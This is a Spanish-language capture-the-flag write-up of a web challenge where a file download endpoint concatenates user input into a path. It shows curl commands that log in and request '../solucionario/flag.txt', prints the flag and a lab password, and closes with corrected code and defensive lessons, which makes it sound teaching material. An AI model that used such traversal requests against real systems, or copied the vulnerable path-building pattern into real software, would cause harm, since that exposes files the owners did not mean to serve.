# EduLab — El archivo oculto

- **Categoría:** Web — 100 pts
- **Autor:** emanuelle
- **Instancia:** http://chals.tropicalhunters.com:9015
- **Flag:** `TH{path_tr4versal_solucionario_filtrado}`

## Enunciado (verbatim)

> La sección de Materiales del campus EduLab deja descargar archivos del curso
> por nombre (GET /api/materials/download?file=). El catálogo público vive en
> una carpeta, pero hay una carpeta hermana, solucionario/, que la interfaz
> nunca enlaza.
>
> El nombre del archivo se concatena a la ruta sin validación. Escápate del
> catálogo público y lee el solucionario filtrado.

## Vulnerabilidad

**Path traversal (Directory Traversal) por concatenación sin sanitizar.**

El endpoint toma el parámetro `file` y lo concatena directo a la ruta del
catálogo público:

```js
// roto — el usuario controla parte de la ruta
const path = join(CATALOG_DIR, req.query.file);   // CATALOG_DIR + "/" + file
sendFile(path);
```

Como no hay validación (ni `basename()`, ni normalización + allowlist, ni
rechazo de `..`), un `../` sube del catálogo a la carpeta hermana
`solucionario/`, que la interfaz nunca enlaza pero que existe en disco.

## Explotación

### 1. Sesión

```sh
curl -c jar -X POST http://chals.tropicalhunters.com:9015/api/auth/login \
  -H 'content-type: application/json' \
  -d '{"username":"ana","password":"VPJPW5HAYuAUP8uf"}'
```

El endpoint de descarga exige la cookie `edulab_token` (como todo `/api/*`).

### 2. Escapar del catálogo

Los nombres "normales" devuelven `{"error":"no encontrado"}` (404):

```
GET /api/materials/download?file=syllabus.pdf   -> 404 no encontrado
```

Subiendo un nivel con `../` se llega a la carpeta hermana que enuncia el reto:

```sh
curl -b "edulab_token=$TOKEN" \
  "http://chals.tropicalhunters.com:9015/api/materials/download?file=../solucionario/flag.txt"
```

```
TH{path_tr4versal_solucionario_filtrado}
```

HTTP 200 con el cuerpo de la flag en crudo (el archivo se sirve tal cual).

### 3. Qué se probó que no sirvió

- `flag.txt`, `notas.txt`, `syllabus.pdf` dentro del catálogo → 404.
- `../solucionario/solucionario.txt` → 404 (el archivo se llama `flag.txt`).

## Causa raíz

La ruta se arma concatenando input del usuario con la base del catálogo, sin
normalizar ni acotar:

```js
// roto
const target = CATALOG_DIR + "/" + req.query.file;
fs.readFile(target);

// corregido: resolver y exigir que quede dentro de la base
const target = path.resolve(CATALOG_DIR, req.query.file);
if (!target.startsWith(path.resolve(CATALOG_DIR) + path.sep)) {
  return res.status(400).json({ error: "ruta inválida" });
}
// mejor todavía: no aceptar rutas del cliente — solo un ID de archivo
// y buscarlo en un allowlist/manifest del catálogo
```

Aprendizajes clave:

1. **Nunca construyas rutas de archivo con strings del usuario.** `..`,
   `%2e%2e%2f` y separadores absolutos son el pan de cada día.
2. **`path.resolve` + verificación de prefijo** es el mínimo; el diseño ideal
   es que el cliente mande un **identificador**, no un nombre de archivo.
3. **"No enlazado" no es "inaccesible"**: si el archivo está en disco y la
   ruta es deducible, la interfaz no protege nada.
4. **Conocer la estructura ayuda**, pero el traversal aquí funcionó de forma
   genérica: `../` + el nombre que ya daba el propio enunciado.

## Reproducción

```sh
python3 edulab-04-el-archivo-oculto/solve.py
```

El script inicia sesión y descarga `../solucionario/flag.txt`, imprimiendo la
flag.

> Instancia compartida, se reinicia cada ~30 minutos. La vulnerabilidad está en
> el manejo de rutas, así que el exploit no cambia con el reinicio.
